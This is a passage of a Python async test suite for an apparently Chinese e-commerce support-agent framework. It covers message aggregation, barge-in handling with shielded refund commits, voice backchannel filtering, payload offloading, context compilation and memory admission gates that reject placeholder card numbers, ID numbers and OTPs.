"""Comprehensive async test suite for Concurrency, Receipt-Grounded Memory & Human-AI Handoff.

Covers:
1. AdaptiveIngressAggregator (0ms EoU bypass, cross-modal instant bundling, slash command atomicity,
   6000ms/5000ms sliding quiet windows, and strict 15000ms starvation deadline cap at time_scale=0.01).
2. SessionTurnCoordinator & sanitize_dangling_tool_calls (stage-aware collision governance,
   monotonic active_epoch before cancel, strict Step A -> Step B causal barge-in history ordering,
   duplicate in-flight write rejection, cancellable precheck, and asyncio.shield critical commits).
3. VoiceBackchannelFilter (head_guard_s=1.0 instant barge-in, middle passive backchannel filtering,
   tail_guard_s=1.0 quick answer capture).
4. PayloadOffloader (>2KB artifact offloading, <200-token projection, JSONPath slice inspection)
   & ReceiptLedgerManager (TOOL_VERIFIED / EMPTY_RESULT / TOOL_ERROR provenance & TTL freshness).
5. ContextCompiler (100% deterministic session prefix freezing & P0..P5 priority knapsack budgeter
   preserving all unfulfilled PinnedCommitments).
6. LongTermMemoryAdmissionGate (3-Filter Test + 5 SoT Redlines) & EpisodicMemoryGate (4-Gate
   troubleshooting extractor with strict PII/entity scrubbing).
7. OutputGroundingAuditor (entity ID verification, completion assertion grounding, honest fallback,
   and Markdown image / XSS HTML exfiltration sanitization).
8. EscalationEngine (declarative rules U01..S02, zero retention loop on U01/S01, idempotency &
   cooldown, WhisperCard zero-repetition fields, atomic ownership transitions, wrap-up writeback,
   and DPOFlywheelSample mining).
"""

from __future__ import annotations

import asyncio
import json
import time
import pytest

from grounding_desk.concurrency import (
    ABORTED_TOOL_PAYLOAD,
    AdaptiveIngressAggregator,
    BotSpeechZone,
    CollisionDecision,
    DuplicateInFlightWriteError,
    RawInboundEvent,
    SessionTurnCoordinator,
    StaleEpochError,
    TurnExecutionContext,
    TurnStage,
    VADAction,
    VoiceBackchannelFilter,
    sanitize_dangling_tool_calls,
)
from grounding_desk.contracts import (
    ARQCheckpoint,
    ConstraintAwareSlotEntry,
    DUCompilationResult,
    DialogueAction,
    DialogueCommand,
    DialogueFrame,
    FrameStatus,
    HumanWrapUpWriteback,
    PinnedCommitment,
    SessionEnvelope,
    SessionOwnership,
    SlotSource,
    SummaryOverlay,
    ToolReceipt,
    UserLongTermPreference,
)
from grounding_desk.handoff import EscalationEngine
from grounding_desk.memory import (
    ContextCompiler,
    EpisodicMemoryGate,
    LongTermMemoryAdmissionGate,
    OutputGroundingAuditor,
    PayloadOffloader,
    ReceiptLedgerManager,
    ToolStepRecord,
)


# ============================================================================
# 1. AdaptiveIngressAggregator Tests
# ============================================================================


async def test_ingress_eou_zero_ms_bypass_punct_length_button_question() -> None:
    agg = AdaptiveIngressAggregator(time_scale=0.01)
    try:
        # Terminal punctuation -> 0ms immediate flush
        b1 = await agg.submit(RawInboundEvent("m1", "sess_eou", "TEXT", "我要退掉昨天买的跑鞋。"))
        assert len(b1) == 1
        assert b1[0].flush_reason == "EOU_TERMINAL_PUNCT"
        assert agg.pending_count("sess_eou") == 0

        # Length >= 40 chars without terminal punctuation -> 0ms immediate flush
        long_text = "我昨天在你们旗舰店买了一双黑色四十二码的竞速跑步鞋今天收到发现左脚鞋底有一处明显开胶想申请换货"
        assert len(long_text) >= 40
        b2 = await agg.submit(RawInboundEvent("m2", "sess_eou", "TEXT", long_text))
        assert len(b2) == 1
        assert b2[0].flush_reason == "EOU_LONG_UTTERANCE"

        # BUTTON modality -> 0ms immediate flush
        b3 = await agg.submit(RawInboundEvent("m3", "sess_eou", "BUTTON", "OPT_ORDER_901A"))
        assert len(b3) == 1
        assert b3[0].flush_reason == "EOU_BUTTON"
        assert b3[0].primary_modality == "BUTTON"

        # Complete question heuristics (>= 12 chars with 吗 / 多少 / 怎么) -> 0ms immediate flush
        for idx, q_text in enumerate(
            [
                "我昨天买的跑鞋现在还能改地址吗",
                "这双鞋子如果现在退货要扣多少运费",
                "昨天提交的退款申请怎么还没有审核通过",
            ],
            start=10,
        ):
            res = await agg.submit(RawInboundEvent(f"mq_{idx}", "sess_eou", "TEXT", q_text))
            assert len(res) == 1
            assert res[0].flush_reason == "EOU_COMPLETE_QUESTION"
    finally:
        await agg.close()


async def test_ingress_cross_modal_instant_flush_image_file_quote() -> None:
    agg = AdaptiveIngressAggregator(time_scale=0.01)
    try:
        # Incomplete text fragments stay buffered
        assert await agg.submit(RawInboundEvent("m1", "sess_mm", "TEXT", "嗯")) == []
        assert await agg.submit(RawInboundEvent("m2", "sess_mm", "TEXT", "帮我看下这双鞋开胶了")) == []
        assert agg.pending_count("sess_mm") == 2

        # IMAGE immediately bundles buffered text + attachment in 0ms!
        flushed_img = await agg.submit(
            RawInboundEvent("m3", "sess_mm", "IMAGE", "oss://shoe_glue_defect.jpg")
        )
        assert len(flushed_img) == 1
        batch = flushed_img[0]
        assert batch.flush_reason == "CROSS_MODAL_INSTANT_FLUSH"
        assert batch.msg_ids == ["m1", "m2", "m3"]
        assert len(batch.attachments) == 1
        assert "帮我看下这双鞋开胶了" in batch.combined_text
        assert "[IMAGE:oss://shoe_glue_defect.jpg]" in batch.combined_text

        # Verify FILE and QUOTE also trigger 0ms cross-modal flush
        assert await agg.submit(RawInboundEvent("m4", "sess_mm", "TEXT", "这是发票凭证")) == []
        flushed_file = await agg.submit(RawInboundEvent("m5", "sess_mm", "FILE", "invoice.pdf"))
        assert len(flushed_file) == 1
        assert flushed_file[0].flush_reason == "CROSS_MODAL_INSTANT_FLUSH"
        assert flushed_file[0].msg_ids == ["m4", "m5"]

        assert await agg.submit(RawInboundEvent("m6", "sess_mm", "TEXT", "针对上面这条")) == []
        flushed_quote = await agg.submit(RawInboundEvent("m7", "sess_mm", "QUOTE", "msg_prev_99"))
        assert len(flushed_quote) == 1
        assert flushed_quote[0].flush_reason == "CROSS_MODAL_INSTANT_FLUSH"
        assert flushed_quote[0].msg_ids == ["m6", "m7"]
    finally:
        await agg.close()


async def test_ingress_slash_command_atomicity() -> None:
    agg = AdaptiveIngressAggregator(time_scale=0.01)
    try:
        assert await agg.submit(RawInboundEvent("m1", "sess_cmd", "TEXT", "那个")) == []
        assert await agg.submit(RawInboundEvent("m2", "sess_cmd", "TEXT", "帮我退昨天买的那双")) == []

        # Slash command flushes buffered text FIRST, then dispatches command separately!
        batches = await agg.submit(RawInboundEvent("m3", "sess_cmd", "TEXT", "/human"))
        assert len(batches) == 2
        assert batches[0].flush_reason == "SLASH_COMMAND_PRE_FLUSH"
        assert batches[0].msg_ids == ["m1", "m2"]
        assert batches[1].flush_reason == "SLASH_COMMAND_ATOMIC"
        assert batches[1].msg_ids == ["m3"]
        assert batches[1].primary_modality == "COMMAND"
        assert batches[1].combined_text == "/human"
    finally:
        await agg.close()


async def test_ingress_sliding_quiet_windows_tiny_vs_incomplete_clause() -> None:
    # time_scale=0.01 => tiny_quiet=60ms (6000ms), fragment_quiet=50ms (5000ms), max_wait=150ms
    agg = AdaptiveIngressAggregator(time_scale=0.01)
    try:
        # 1) Tiny dangling token (<= 6 chars: "嗯") waits 60ms sliding window
        t0 = time.monotonic()
        assert await agg.submit(RawInboundEvent("t1", "sess_tiny", "TEXT", "嗯")) == []
        await asyncio.sleep(0.035)
        assert agg.flushed_queue.empty()
        # Second tiny token ("那个") slides window by another 60ms
        assert await agg.submit(RawInboundEvent("t2", "sess_tiny", "TEXT", "那个")) == []
        await asyncio.sleep(0.035)
        assert agg.flushed_queue.empty()  # 70ms total, but only 35ms since t2!

        batch_tiny = await asyncio.wait_for(agg.flushed_queue.get(), timeout=0.2)
        elapsed_tiny = time.monotonic() - t0
        assert batch_tiny.flush_reason == "QUIET_WINDOW_EXPIRED"
        assert batch_tiny.msg_ids == ["t1", "t2"]
        assert elapsed_tiny >= 0.085

        # 2) Incomplete clause (> 6 chars: "帮我退昨天买的那双", 9 chars) waits 50ms quiet window
        t1 = time.monotonic()
        assert (
            await agg.submit(RawInboundEvent("c1", "sess_clause", "TEXT", "帮我退昨天买的那双"))
            == []
        )
        batch_clause = await asyncio.wait_for(agg.flushed_queue.get(), timeout=0.2)
        elapsed_clause = time.monotonic() - t1
        assert batch_clause.flush_reason == "QUIET_WINDOW_EXPIRED"
        assert batch_clause.msg_ids == ["c1"]
        assert 0.045 <= elapsed_clause < 0.14
    finally:
        await agg.close()


async def test_ingress_max_wait_starvation_deadline_cap() -> None:
    # time_scale=0.01 => tiny_quiet=60ms, fragment_quiet=50ms, max_wait=150ms
    agg = AdaptiveIngressAggregator(time_scale=0.01)
    try:
        t_start = time.monotonic()
        # Drip fragments every 35ms so quiet window never naturally expires before 150ms cap
        for i in range(5):
            immediate = await agg.submit(
                RawInboundEvent(f"drip_{i}", "sess_starve", "TEXT", "嗯")
            )
            if immediate:
                break
            if not agg.flushed_queue.empty():
                break
            await asyncio.sleep(0.035)

        batch = await asyncio.wait_for(agg.flushed_queue.get(), timeout=0.2)
        total_elapsed = time.monotonic() - t_start
        assert batch.flush_reason == "MAX_WAIT_STARVATION_CAP"
        assert len(batch.events) >= 4
        assert total_elapsed < 0.23  # Strictly capped near 150ms!
    finally:
        await agg.close()


# ============================================================================
# 2. SessionTurnCoordinator & Dangling Tool Call Sanitizer Tests
# ============================================================================


async def test_sanitize_dangling_tool_calls_patches_unclosed_only() -> None:
    history = [
        {"role": "user", "content": "帮我查订单和物流"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                {"id": "call_ok", "function": {"name": "get_order"}},
                {"id": "call_dangling_1", "function": {"name": "get_logistics"}},
                {"id": "call_dangling_2", "function": {"name": "get_refund_policy"}},
            ],
        },
        {"role": "tool", "tool_call_id": "call_ok", "content": '{"order_id":"ORD-100"}'},
    ]

    patched = sanitize_dangling_tool_calls(history)
    assert patched == 2
    assert len(history) == 5
    assert history[3] == {
        "role": "tool",
        "tool_call_id": "call_dangling_1",
        "content": ABORTED_TOOL_PAYLOAD,
    }
    assert history[4] == {
        "role": "tool",
        "tool_call_id": "call_dangling_2",
        "content": ABORTED_TOOL_PAYLOAD,
    }
    assert json.loads(history[3]["content"]) == {
        "status": "ABORTED_BY_USER_BARGE_IN",
        "side_effect_committed": False,
    }
    # Idempotent on second run
    assert sanitize_dangling_tool_calls(history) == 0


async def test_turn_coordinator_spam_and_rate_limit_rejection() -> None:
    coord = SessionTurnCoordinator(
        "sess_rate",
        spam_dedup_window_s=1.0,
        rate_limit_window_s=5.0,
        max_turns_per_window=3,
    )
    gate = asyncio.Event()

    async def slow_runner(ctx: TurnExecutionContext) -> str:
        await gate.wait()
        return "done"

    r1 = await coord.submit_turn("查一下订单状态", slow_runner)
    assert r1.decision == CollisionDecision.ACCEPT

    # Identical spam burst rejected without cancelling active turn
    r_dup = await coord.submit_turn("  查一下订单状态  ", slow_runner)
    assert r_dup.decision == CollisionDecision.REJECT
    assert r_dup.reason == "DUPLICATE_SPAM_BURST"
    assert coord.active_epoch == 1

    # Distinct messages consume remaining window quota (2 and 3), then 4th hits rate limit
    r2 = await coord.submit_turn("改成查昨天那单", slow_runner)
    assert r2.decision == CollisionDecision.INTERRUPT
    r3 = await coord.submit_turn("再加看下运费险", slow_runner)
    assert r3.decision == CollisionDecision.INTERRUPT
    r4 = await coord.submit_turn("第四条超频消息", slow_runner)
    assert r4.decision == CollisionDecision.REJECT
    assert r4.reason == "RATE_LIMIT_EXCEEDED"

    gate.set()
    await coord.wait_idle()


async def test_turn_coordinator_barge_in_epoch_monotonicity_and_strict_causal_history() -> None:
    env = SessionEnvelope(session_id="sess_barge", authenticated_user_id="UID-8801")
    coord = SessionTurnCoordinator("sess_barge", envelope=env)

    stream_started = asyncio.Event()
    epoch_seen_during_cancel: list[int] = []
    stale_write_blocked = False

    async def turn1_runner(ctx: TurnExecutionContext) -> None:
        nonlocal stale_write_blocked
        ctx.set_stage(TurnStage.READ_ONLY_TOOL)
        # Simulate an unclosed assistant tool call + streamed partial chunks before barge-in
        coord.history.append(
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [{"id": "tc_logistics_9", "function": {"name": "query_trace"}}],
            }
        )
        ctx.emit_stream_chunk("正在为您核实昨天的跑鞋订单，")
        ctx.emit_stream_chunk("目前物流显示")
        stream_started.set()
        try:
            await asyncio.sleep(10.0)
        except asyncio.CancelledError:
            # Verify active_epoch ALREADY incremented BEFORE cancel was delivered!
            epoch_seen_during_cancel.append(coord.active_epoch)
            try:
                ctx.emit_stream_chunk("这段过期流式输出绝不能写入")
            except StaleEpochError:
                stale_write_blocked = True
            raise

    async def turn2_runner(ctx: TurnExecutionContext) -> str:
        ctx.emit_stream_chunk("好的，已切换到退货流程。")
        return "turn2_ok"

    sub1 = await coord.submit_turn("查下昨天买的跑鞋到哪了", turn1_runner)
    assert sub1.decision == CollisionDecision.ACCEPT
    assert sub1.epoch == 1
    await stream_started.wait()

    # User barges in mid-stream!
    sub2 = await coord.submit_turn("算了不查物流了，直接帮我退货", turn2_runner)
    assert sub2.decision == CollisionDecision.INTERRUPT
    assert sub2.epoch == 2
    assert env.active_turn_epoch == 2
    assert epoch_seen_during_cancel == [2]  # Incremented BEFORE cancelling turn 1!
    assert stale_write_blocked is True
    assert sub2.patched_tool_calls == 1
    assert await sub2.wait() == "turn2_ok"

    # Verify strict causal ordering in history:
    # [0] User 1 -> [1] Assistant tool_call -> [2] Patched ABORTED tool receipt ->
    # [3] Sealed Assistant "<seen_prefix> [interrupted_by_user]" -> [4] User 2 -> [5] Assistant 2
    assert coord.history[0] == {"role": "user", "content": "查下昨天买的跑鞋到哪了"}
    assert coord.history[1]["role"] == "assistant"
    assert coord.history[2] == {
        "role": "tool",
        "tool_call_id": "tc_logistics_9",
        "content": ABORTED_TOOL_PAYLOAD,
    }
    assert coord.history[3] == {
        "role": "assistant",
        "content": "正在为您核实昨天的跑鞋订单，目前物流显示 [interrupted_by_user]",
    }
    assert coord.history[4] == {"role": "user", "content": "算了不查物流了，直接帮我退货"}
    assert coord.history[5] == {"role": "assistant", "content": "好的，已切换到退货流程。"}


async def test_turn_coordinator_guarded_write_barge_in_during_precheck() -> None:
    coord = SessionTurnCoordinator("sess_precheck")
    in_precheck = asyncio.Event()
    commit_called = False

    async def turn1(ctx: TurnExecutionContext) -> None:
        async def precheck() -> dict[str, str]:
            in_precheck.set()
            await asyncio.sleep(5.0)
            return {"eligible": "yes"}

        async def commit() -> dict[str, str]:
            nonlocal commit_called
            commit_called = True
            return {"refund_id": "RF-999"}

        await ctx.execute_guarded_write("refund:ORD-700", precheck, commit)

    async def turn2(ctx: TurnExecutionContext) -> str:
        return "aborted_cleanly_before_commit"

    await coord.submit_turn("提交退款", turn1)
    await in_precheck.wait()
    assert coord.critical_write_locked is False

    # Barge-in during precheck MUST interrupt and prevent commit!
    sub2 = await coord.submit_turn("等等先不退了！", turn2)
    assert sub2.decision == CollisionDecision.INTERRUPT
    assert await sub2.wait() == "aborted_cleanly_before_commit"
    assert commit_called is False
    assert "refund:ORD-700" not in coord.committed_write_receipts


async def test_turn_coordinator_guarded_write_shielded_commit_and_enqueue_collision() -> None:
    coord = SessionTurnCoordinator("sess_crit")
    commit_started = asyncio.Event()
    release_commit = asyncio.Event()
    execution_order: list[str] = []

    async def turn1(ctx: TurnExecutionContext) -> dict[str, str]:
        async def precheck() -> dict[str, str]:
            execution_order.append("turn1_precheck")
            return {"order_id": "ORD-888"}

        async def critical_commit() -> dict[str, str]:
            execution_order.append("turn1_commit_start")
            commit_started.set()
            await release_commit.wait()
            execution_order.append("turn1_commit_done")
            coord.history.append(
                {"role": "assistant", "content": "退款已提交成功，单号 RF-88801。"}
            )
            return {"refund_id": "RF-88801"}

        return await ctx.execute_guarded_write(
            "refund_commit:ORD-888", precheck, critical_commit
        )

    async def turn2(ctx: TurnExecutionContext) -> str:
        execution_order.append("turn2_after_commit")
        return "turn2_ran_after_shielded_write"

    sub1 = await coord.submit_turn("确认执行退款", turn1)
    assert sub1.decision == CollisionDecision.ACCEPT
    await commit_started.wait()
    assert coord.critical_write_locked is True

    # Duplicate in-flight write with same tool_key MUST be rejected!
    with pytest.raises(DuplicateInFlightWriteError) as exc_info:
        await coord.execute_guarded_write(
            "refund_commit:ORD-888",
            lambda: asyncio.sleep(0),
            lambda: asyncio.sleep(0),
        )
    assert "DUPLICATE_IN_FLIGHT_WRITE_REJECTED" in str(exc_info.value)

    # Barge-in during critical commit MUST ENQUEUE instead of cancelling!
    sub2 = await coord.submit_turn("顺便问下多久到账？", turn2)
    assert sub2.decision == CollisionDecision.ENQUEUE

    # Release critical commit and verify receipt is preserved & turn 2 runs strictly after turn 1
    release_commit.set()
    res1 = await sub1.wait()
    res2 = await sub2.wait()
    assert res1 == {"refund_id": "RF-88801"}
    assert res2 == "turn2_ran_after_shielded_write"
    assert coord.committed_write_receipts["refund_commit:ORD-888"] == {"refund_id": "RF-88801"}
    assert execution_order == [
        "turn1_precheck",
        "turn1_commit_start",
        "turn1_commit_done",
        "turn2_after_commit",
    ]
    assert coord.critical_write_locked is False


async def test_turn_coordinator_direct_cancel_during_shielded_commit_preserves_receipt() -> None:
    coord = SessionTurnCoordinator("sess_shield_force")
    in_commit = asyncio.Event()
    finish_gateway = asyncio.Event()

    async def precheck() -> bool:
        return True

    async def payment_refund_commit() -> dict[str, str]:
        in_commit.set()
        await finish_gateway.wait()
        return {"refund_id": "RF-SHIELD-777", "status": "SETTLED"}

    outer_task = asyncio.create_task(
        coord.execute_guarded_write("pay_refund:ORD-777", precheck, payment_refund_commit)
    )
    await in_commit.wait()
    assert coord.critical_write_locked is True

    # Even if outer caller forcibly cancels outer_task, asyncio.shield keeps payment_refund_commit alive!
    outer_task.cancel()
    with pytest.raises(asyncio.CancelledError):
        await outer_task

    # Lock remains held until underlying shielded payment commit finishes!
    assert coord.critical_write_locked is True
    finish_gateway.set()
    await coord.wait_idle()

    assert coord.critical_write_locked is False
    assert coord.committed_write_receipts["pay_refund:ORD-777"] == {
        "refund_id": "RF-SHIELD-777",
        "status": "SETTLED",
    }


# ============================================================================
# 3. VoiceBackchannelFilter Tests
# ============================================================================


async def test_voice_backchannel_filter_head_guard_instant_barge_in() -> None:
    vbf = VoiceBackchannelFilter(head_guard_s=1.0, tail_guard_s=1.0)
    # Within first 1.0s of bot speech, even short 1-2 char words ("不对", "停") trigger instant barge-in
    d1 = vbf.evaluate("不对", bot_elapsed_s=0.35, bot_total_duration_s=6.0)
    assert d1.zone == BotSpeechZone.HEAD_GUARD
    assert d1.action == VADAction.INSTANT_BARGE_IN
    assert d1.should_stop_tts is True
    assert d1.forward_to_next_turn is True


async def test_voice_backchannel_filter_middle_window_filters_passive_allows_objections() -> None:
    vbf = VoiceBackchannelFilter(head_guard_s=1.0, tail_guard_s=1.0)
    for passive in ("嗯嗯", "好的。", "明白！", "知道了"):
        decision = vbf.evaluate(passive, bot_elapsed_s=2.4, bot_total_duration_s=6.0)
        assert decision.zone == BotSpeechZone.MIDDLE_BODY
        assert decision.action == VADAction.IGNORE_BACKCHANNEL
        assert decision.should_stop_tts is False
        assert decision.forward_to_next_turn is False

    # Semantic objection / command in middle window MUST trigger instant barge-in
    obj = vbf.evaluate("不对，我要退的是昨天那双黑色跑鞋", bot_elapsed_s=2.5, bot_total_duration_s=6.0)
    assert obj.zone == BotSpeechZone.MIDDLE_BODY
    assert obj.action == VADAction.INSTANT_BARGE_IN
    assert obj.should_stop_tts is True


async def test_voice_backchannel_filter_tail_guard_captures_quick_answers() -> None:
    vbf = VoiceBackchannelFilter(head_guard_s=1.0, tail_guard_s=1.0)
    # Final 1.0s (elapsed=5.3s of 6.0s -> remaining 0.7s <= 1.0s): "好的" is captured as next-turn input!
    tail_ans = vbf.evaluate("好的", bot_elapsed_s=5.3, bot_total_duration_s=6.0)
    assert tail_ans.zone == BotSpeechZone.TAIL_GUARD
    assert tail_ans.action == VADAction.CAPTURE_NEXT_TURN
    assert tail_ans.should_stop_tts is False
    assert tail_ans.forward_to_next_turn is True


# ============================================================================
# 4. PayloadOffloader & ReceiptLedgerManager Tests
# ============================================================================


async def test_payload_offloader_over_2kb_projection_and_jsonpath_slices() -> None:
    offloader = PayloadOffloader(max_inline_bytes=2048)
    huge_payload = {
        "order_id": "ORD-20260901A",
        "waybill_id": "SF-7788990011",
        "status": "IN_TRANSIT",
        "pay_amount": 499.0,
        "currency": "CNY",
        "pricing_breakdown": {
            "item_subtotal": 549.0,
            "platform_coupon": -50.0,
            "shipping_fee": 0.0,
            "final_paid": 499.0,
        },
        "warehouse_trace": [
            {
                "step": idx,
                "hub": f"华东转运中心节点_{idx:02d}",
                "detail": "快件已完成自动化分拣扫描并发往下一集散站点，包装完好无异常记录",
                "ts": f"2026-12-27T{idx % 24:02d}:15:00+08:00",
            }
            for idx in range(1, 28)
        ],
    }

    res = offloader.offload("sess_erp", "call_99", huge_payload)
    assert res.offloaded is True
    assert res.raw_byte_size > 2048
    assert res.artifact_uri == "artifact://sess_erp/call_99.json"
    assert res.estimated_tokens < 200
    assert "ORD-20260901A" in res.entity_refs
    assert "SF-7788990011" in res.entity_refs

    # Dotted & slice JSONPath inspection
    last_three = offloader.inspect_artifact(res.artifact_uri, "$.warehouse_trace[-3:]")
    assert len(last_three) == 3
    assert [item["step"] for item in last_three] == [25, 26, 27]

    pricing = offloader.inspect_artifact(res.artifact_uri, "$.pricing_breakdown")
    assert pricing["final_paid"] == 499.0
    assert offloader.inspect_artifact(res.artifact_uri, "$.pricing_breakdown.platform_coupon") == -50.0


async def test_receipt_ledger_provenance_and_freshness_ttl() -> None:
    ledger = ReceiptLedgerManager(session_id="sess_rcp")
    base_ts = 1_700_000_000.0

    # Verified receipt (TTL 60s)
    ledger.record_tool_outcome(
        "query_order",
        "TOOL_VERIFIED",
        payload={"order_id": "ORD-501", "waybill_id": "SF-501"},
        ttl_seconds=60,
        verified_at_ts=base_ts,
    )
    # EMPTY_RESULT and TOOL_ERROR MUST NOT pollute verified entities even if caller passed entity_refs
    ledger.record_tool_outcome(
        "query_refund",
        "EMPTY_RESULT",
        entity_refs=["RF-GHOST-1"],
        verified_at_ts=base_ts,
    )
    ledger.record_tool_outcome(
        "create_refund",
        "TOOL_ERROR",
        entity_refs=["RF-GHOST-2"],
        error_code="GATEWAY_504",
        verified_at_ts=base_ts,
    )

    assert ledger.get_verified_entities(require_fresh=False) == {"ORD-501", "SF-501"}
    assert ledger.get_verified_entities(require_fresh=True, now_ts=base_ts + 30.0) == {
        "ORD-501",
        "SF-501",
    }
    # After 61 seconds, stale receipts are excluded when require_fresh=True
    assert ledger.get_verified_entities(require_fresh=True, now_ts=base_ts + 61.0) == set()
    assert ledger.get_verified_entities(require_fresh=False, now_ts=base_ts + 61.0) == {
        "ORD-501",
        "SF-501",
    }


# ============================================================================
# 5. ContextCompiler Tests
# ============================================================================


async def test_context_compiler_session_prefix_freezing_determinism() -> None:
    compiler = ContextCompiler()
    env = SessionEnvelope(session_id="sess_cache", authenticated_user_id="UID-101")

    noisy_sys_t1 = (
        "You are Grounding-Desk Agent.\n"
        "current_time: 2026-12-27T20:53:22+08:00\n"
        "Generated at 2026-12-27 20:53:22 for policy v2."
    )
    flow_specs = [{"flow_id": "refund_order", "required_slots": ["order_id", "reason"]}]

    c1 = compiler.compile(
        env,
        system_instruction=noisy_sys_t1,
        flow_specifications=flow_specs,
        messages=[{"role": "user", "content": "我要退货"}],
    )
    assert "2026-12-27T20:53:22" not in c1.frozen_system_prefix
    assert env.frozen_system_prefix_hash == c1.cache_prefix_hash

    # Turn 2: advance turn_index, mutate slots, pass different wall-clock timestamp in system_instruction
    env.turn_index = 2
    env.frame_stack.append(DialogueFrame(flow_id="refund_order"))
    noisy_sys_t2 = (
        "You are Grounding-Desk Agent.\n"
        "current_time: 2026-12-27T21:19:59+08:00\n"
        "Generated at 2026-12-27 21:19:59 for policy v2."
    )
    c2 = compiler.compile(
        env,
        system_instruction=noisy_sys_t2,
        flow_specifications=flow_specs,
        messages=[
            {"role": "user", "content": "我要退货"},
            {"role": "assistant", "content": "请问退哪一单？"},
            {"role": "user", "content": "昨天买的那双跑鞋"},
        ],
    )
    assert c2.cache_prefix_hash == c1.cache_prefix_hash
    assert c2.frozen_system_prefix == c1.frozen_system_prefix
    assert c2.rendered_prompt.startswith(c1.frozen_system_prefix)


async def test_context_compiler_priority_knapsack_never_drops_unfulfilled_commitments() -> None:
    compiler = ContextCompiler(default_system_instruction="Core Policy.")
    env = SessionEnvelope(session_id="sess_knapsack", authenticated_user_id="UID-202")
    env.frame_stack.append(
        DialogueFrame(
            frame_id="frm_active",
            flow_id="exchange_shoe",
            status=FrameStatus.ACTIVE,
            local_slots={
                "order_id": ConstraintAwareSlotEntry(
                    value="ORD-901", source=SlotSource.TOOL_VERIFIED, confirmed=True
                )
            },
        )
    )
    commitments = [
        PinnedCommitment(
            commitment_id="pin_urgent_1",
            session_id="sess_knapsack",
            created_at_turn=1,
            promise_type="SLA_CALLBACK",
            exact_terms="承诺今日 18:00 前反馈仓库拦截结果",
            bound_order_id="ORD-901",
            fulfilled=False,
        ),
        PinnedCommitment(
            commitment_id="pin_urgent_2",
            session_id="sess_knapsack",
            created_at_turn=2,
            promise_type="COMPENSATION_COUPON",
            exact_terms="核实延误后补发 20 元无门槛券",
            amount_cny=20.0,
            fulfilled=False,
        ),
        PinnedCommitment(
            commitment_id="pin_done_0",
            session_id="sess_knapsack",
            created_at_turn=0,
            promise_type="FEE_WAIVER",
            exact_terms="已减免首重运费",
            fulfilled=True,
        ),
    ]
    receipts = [
        ToolReceipt(
            session_id="sess_knapsack",
            turn_index=i,
            tool_name="query_order",
            provenance="TOOL_VERIFIED",
            entity_refs=[f"ORD-90{i}"],
            summary_facts={"status": "SHIPPED", "note": "详细物流轨迹摘要信息" * 3},
        )
        for i in range(1, 5)
    ]
    raw_messages = [
        {"role": "user" if i % 2 == 0 else "assistant", "content": f"第{i}轮历史对话详细内容记录文本" * 3}
        for i in range(1, 13)
    ]
    raw_snapshot = list(raw_messages)
    overlay = SummaryOverlay(
        session_id="sess_knapsack",
        covered_up_to_turn=8,
        overlay_summary="前8轮用户咨询了尺码偏小问题并初步确认了订单号与换货意向。" * 3,
        original_token_estimate=500,
        compressed_token_estimate=90,
    )
    prefs = [
        UserLongTermPreference(
            user_id="UID-202",
            category="SIZE_PREFERENCE",
            fact="常穿 42 码跑鞋",
            source_session_id="sess_0",
        ),
        UserLongTermPreference(
            user_id="UID-202",
            category="DELIVERY_WINDOW",
            fact="晚上 19 点后顺丰上门派送",
            source_session_id="sess_0",
        ),
    ]

    # Tight budget forces dropping lower-priority P5/P4/older P3/older P2 while keeping P0 + P1 intact!
    compiled = compiler.compile(
        env,
        max_token_budget=340,
        commitments=commitments,
        receipts=receipts,
        messages=raw_messages,
        summary_overlay=overlay,
        preferences=prefs,
    )

    assert compiled.total_estimated_tokens <= 340
    assert compiled.pinned_commitments_included == ["pin_urgent_1", "pin_urgent_2"]
    assert "承诺今日 18:00 前反馈仓库拦截结果" in compiled.rendered_prompt
    assert "核实延误后补发 20 元无门槛券" in compiled.rendered_prompt
    assert "frm_active" in compiled.rendered_prompt
    # Lower priority items shed gracefully, and raw_messages is non-destructively preserved!
    assert sum(compiled.dropped_counts.values()) > 0
    assert raw_messages == raw_snapshot
    assert len(compiled.audit_trace) >= 4


# ============================================================================
# 6. LongTermMemoryAdmissionGate & EpisodicMemoryGate Tests
# ============================================================================


async def test_long_term_memory_admission_gate_rejects_all_5_sot_redlines() -> None:
    gate = LongTermMemoryAdmissionGate()

    prohibited_samples = [
        # 1. Real-time balances / quotas / coupons
        "用户账户余额还有 268.50 元",
        "本月免运费退货可用配额 3 次",
        "会员账户当前有 4500 积分",
        "账户里还有 2 张优惠券未使用",
        # 2. Dynamic fulfillment / inventory states
        "订单目前已经发货",
        "顺丰快件正在派送中",
        "售后单当前处于退款审核中",
        "黑色 42 码仓库库存还剩 3 双",
        # 3. Relative countdowns & transient travel
        "价保申请有效期还剩 5 天",
        "无门槛红包明天到期",
        "用户今天在杭州出差不便收快递",
        # 4. Sensitive credentials & card/ID numbers
        "用户刚才提供的短信验证码是 492817",
        "登录一次性 OTP 密码 883920",
        "退款储蓄卡号 6222021001123456789",
        "实名身份证号 310101199205183319",
        # 5. Unverified customer compensation claims
        "用户说上次客服答应赔我 100 元现金",
    ]

    for fact in prohibited_samples:
        verdict = gate.evaluate_candidate(fact)
        assert verdict.admitted is False, f"Should have rejected prohibited fact: {fact}"
        assert verdict.rejection_reason is not None


async def test_long_term_memory_admission_gate_admits_durable_preferences() -> None:
    gate = LongTermMemoryAdmissionGate()

    expected = [
        ("常穿 42 码", "SIZE_PREFERENCE"),
        ("晚上 19 点后顺丰上门", "DELIVERY_WINDOW"),
        ("习惯粤语/英文沟通", "COMMUNICATION_STYLE"),
        ("曾因放驿站不电联升级投诉", "ESCALATION_HISTORY"),
    ]

    for fact, expected_category in expected:
        verdict, pref = gate.admit_preference("UID-99", "sess_pref", fact)
        assert verdict.admitted is True, f"Should have admitted durable fact: {fact}"
        assert verdict.passed_shelf_life_30d is True
        assert verdict.passed_not_sot_realtime is True
        assert verdict.passed_behavioral_gain is True
        assert verdict.passed_no_sensitive_secret is True
        assert pref is not None
        assert pref.category == expected_category


async def test_episodic_memory_4_gate_extractor_and_pii_desensitization() -> None:
    ep_gate = EpisodicMemoryGate()

    steps = [
        ToolStepRecord(
            tool_name="query_order_detail",
            outcome_status="TOOL_VERIFIED",
            finding_or_error="Order ORD-20268812 locked by split-shipment sub-package",
        ),
        ToolStepRecord(
            tool_name="query_wms_subpackages",
            outcome_status="TOOL_ERROR",
            finding_or_error="WMS_SUBPKG_MISMATCH on SF-992817263",
        ),
        ToolStepRecord(
            tool_name="rebind_aftersales_subpackage",
            outcome_status="TOOL_VERIFIED",
            finding_or_error="Created RF-7718293 for UID-55192",
